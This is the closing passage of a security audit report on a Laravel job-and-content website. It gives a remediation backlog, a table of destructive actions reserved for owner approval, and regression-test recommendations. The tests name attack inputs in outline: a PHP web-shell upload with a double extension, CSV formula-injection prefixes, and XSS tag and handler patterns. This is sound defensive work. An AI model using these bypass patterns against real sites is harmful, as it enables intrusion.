5. **SEC-E5/E6/E7:** Replace `HtmlSanitizerService::clean` with HTMLPurifier (tight allowlist); add the 15 bypass payloads as a regression dataset; restrict `config_google_analytics` to superadmin; fix `strip_tags` outputs (purify or escape).
6. **SEC-E8:** Flip legacy-hash fallback to default-off with a dated sunset; force-reset non-migrated accounts after the window.
7. **SEC-E10:** Gate/remove `/api/docs` + `/api/openapi.yaml` in production.
8. **SEC-E11/E12:** Sanitize CSV export cells (formula-injection prefix); restrict CV uploads to `pdf` (or add AV scan + HR handling advisory).
9. **SEC-E13:** Cap CSV import rows, chunk commits, truncate to column sizes, generic failure messages.
10. **SEC-E18:** Fix `ContactService` field mapping; verify stored messages/IPs; add regression test.
11. **SEC-E9/E16:** Gate exports per role matrix; log all exports + single-CV downloads.

### P2 — Defense in depth / hardening backlog

12. **SEC-E14:** CAPTCHA (or honeypot + rate quotas) on public contact/career forms; CV storage quota + alerting.
13. **SEC-E15:** Unify upload pipeline (finfo → allowlist → `getimagesize` enforcement → re-encode → server MIME); serve `*.pdf` uploads with `attachment` disposition; server-level `nosniff` for `public/uploads`.
14. **SEC-E17:** Cap bulk-ZIP selections, unique temp names, scheduled temp cleanup.
15. **SEC-E19/E20:** `min:12` + complexity for admin passwords; document remember-me/session-lifetime posture; add a password-reset flow.
16. **SEC-E21:** Self-host AOS/GLightbox/FontAwesome; add SRI to anything remaining on CDN; review GTM necessity.
17. **SEC-E22 + nits:** remove dead `svg` arm and `user_group_id` references; escape `admin/hero-slides/index:44`; fix `application_id` key (`formtuyendung_id`); deploy-verify assertion for `APP_DEBUG`/`APP_ENV`/no-test-users.

---

## 6. Do NOT Implement Without Owner Approval (destructive / irreversible)

| # | Action | Why approval is required |
|---|--------|--------------------------|
| 1 | **Deleting** test-user rows from `oc_user` | Destroys forensic linkage (who created them, associated audit rows). Disable first; delete only after sign-off. |
| 2 | Truncating/pruning audit logs as "cleanup" | Same as above, worse — destroys compliance trail. Note any admin can do this today (SEC-E3); do not exercise it. |
| 3 | Dropping the legacy MD5/SHA1 login branch outright | May lock out unmigrated legacy accounts with no reset flow (none exists). Sunset + force-reset, not sudden removal. |
| 4 | Deleting legacy CV files under `public/` or migrating disks | Prior audit notes legacy public-path CVs; removal breaks download links. Migrate-then-verify only. |
| 5 | Widening CSP further (e.g. `script-src *`) to "fix" a widget | Masks stored-XSS sinks (SEC-E6). Fix the sink, not the policy. |
| 6 | Re-exempting any admin/session route from CSRF | Re-opens SEC-A1. Use Sanctum tokens on a separate prefix for machine clients. |
| 7 | Running test suites or seeders against `database.sqlite` / production DB | This is how test accounts got into the live file. Tests must target `testing.sqlite` only (per `phpunit.xml:21`). |
| 8 | Committing real `.env.production` secrets (DB/SMTP passwords) | File contains placeholder secrets today — keep it that way; inject via host env/secret store. |
| 9 | Auto-deleting `storage/app/temp` blindly via cron | May remove in-progress ZIPs; scope by age (>24h) and pattern. |

---

## 7. Verification / Test Recommendations

**Immediate (prove P0):**
- `SELECT username,role,status FROM oc_user WHERE username LIKE '%test%' OR username LIKE 'bulk_%';` → zero rows with `status=1`.
- Login attempts as each disabled test user → rejected; `admin`/`editor` log in with new secrets only; old `<redacted>`/`<redacted>`/`<redacted>` rejected.
- `editor` session POSTs to `/cpanellogin/audit-logs/prune` → 403 after fix; superadmin succeeds (test env only — never prune prod logs for the test).
- `grep -rn "<redacted>\|<redacted>\|<redacted>" docs/ database/seeders/` → no hits outside this report's historical record.

**Regression suite additions (PHPUnit):**
- Sanitizer dataset: the 15 payloads in §4.3 — assert output contains no `on\w+=`, no `javascript:`, no `<script|iframe|meta|base|link|object|embed|form|math`, and (for the Benign cases) that `<p><a href="https://…">` survives.
- Authorization matrix test: for each role × each destructive/export endpoint, assert 200/302 vs 403 per §4.2 table.
- Upload tests: `x.php` with JPEG magic + `shell.php.jpg` double extension → stored as UUID with safe extension, never executable; `doc` CV rejected after PDF-only change; PDF served with `attachment` disposition.
- CSV tests: cells beginning `= + - @` exported with leading-quote guard; 5,000-row import completes via chunked commits; oversized import rejected with generic message.
- Contact test: submit via `ContactRequest` → assert `message` and `ip_address` persisted (catches SEC-E18 class regressions).
- API tests: admin endpoints without CSRF token → 419; public apply/contact within throttle → 200/201, over-limit → 429; `/api/docs` + `/api/openapi.yaml` → 404/403 when `APP_ENV=production`.

**Operational:**
- Deploy-verify gate: `APP_DEBUG=false`, `APP_ENV=production`, no `*_test`/`bulk_*` active users, `.env.production` secret placeholders replaced via host env.
- Quarterly: re-run this report's payload/test list, review `admin`/`editor` password age, audit `redirects` + `config_google_analytics` + banner image paths for unexpected entries, confirm `storage/app/temp` cleanup job runs.

---

## 8. Appendix — Files Cited (evidence index)

`app/Services/HtmlSanitizerService.php:17-31` · `app/Http/Middleware/VerifyCsrfToken.php:14-19` · `app/Http/Middleware/SecurityHeaders.php:35-51` · `app/Http/Middleware/AssignRequestId.php:20-22` · `app/Http/Middleware/AdminAuth.php:12-18` · `app/Http/Controllers/Admin/AuthController.php:31-107` · `app/Http/Controllers/Admin/MediaController.php:74-277` · `app/Http/Controllers/Admin/ImageUploadController.php:12-81` · `app/Http/Controllers/Admin/FormtuyendungController.php:19-150` · `app/Http/Controllers/Admin/DataExchangeController.php:18-49` · `app/Services/DataExchangeService.php:22-310` · `app/Services/CareerService.php:33-59` · `app/Services/ContactService.php:15-23` · `app/Services/SettingService.php:16-26` · `app/Services/BulkActionService.php:20-98` · `app/Http/Controllers/Admin/VideoController.php:184-205` · `app/Http/Controllers/Admin/AuditLogController.php:67-164` · `app/Http/Controllers/Admin/UserController.php:15-46` · `app/Http/Controllers/Admin/SettingController.php:18-31` · `app/Http/Controllers/Admin/RedirectController.php:32-49` · `app/Http/Middleware/UrlRedirectMiddleware.php:27-30` · `app/Http/Controllers/Api/v1/CareerApiController.php:34-49` · `app/Policies/UserPolicy.php` · `app/Policies/SettingPolicy.php:18-25` · `app/Models/Contact.php:14` · `app/Models/Formtuyendung.php:13-14` · `app/Http/Requests/CareerApplyRequest.php:22` · `app/Http/Requests/ContactRequest.php:16-22` · `app/Http/Requests/Admin/UserStoreRequest.php:19` · `app/Http/Requests/Admin/SettingUpdateRequest.php:14-19` · `routes/api.php:21-65` · `routes/admin.php:36-39` · `routes/web.php:43-76` · `app/Providers/RouteServiceProvider.php:35-42` · `config/session.php` · `config/hashing.php` · `database/seeders/UserSeeder.php:24-33` · `phpunit.xml:21` · `.env.production:9,42` · `resources/views/frontend/layouts/main.blade.php:52-57,104-106,154-156` · `resources/views/frontend/home/partials/video-showcase.blade.php:17` · `resources/views/frontend/home/partials/hero.blade.php:26-37` · `resources/views/frontend/contact.blade.php:75` · `docs/audit/final-project-handover-report.md:91-94` · live DB `database/database.sqlite` table `oc_user` (queried 2026-10-20).

*End of report. No repository code was modified in producing this review.*
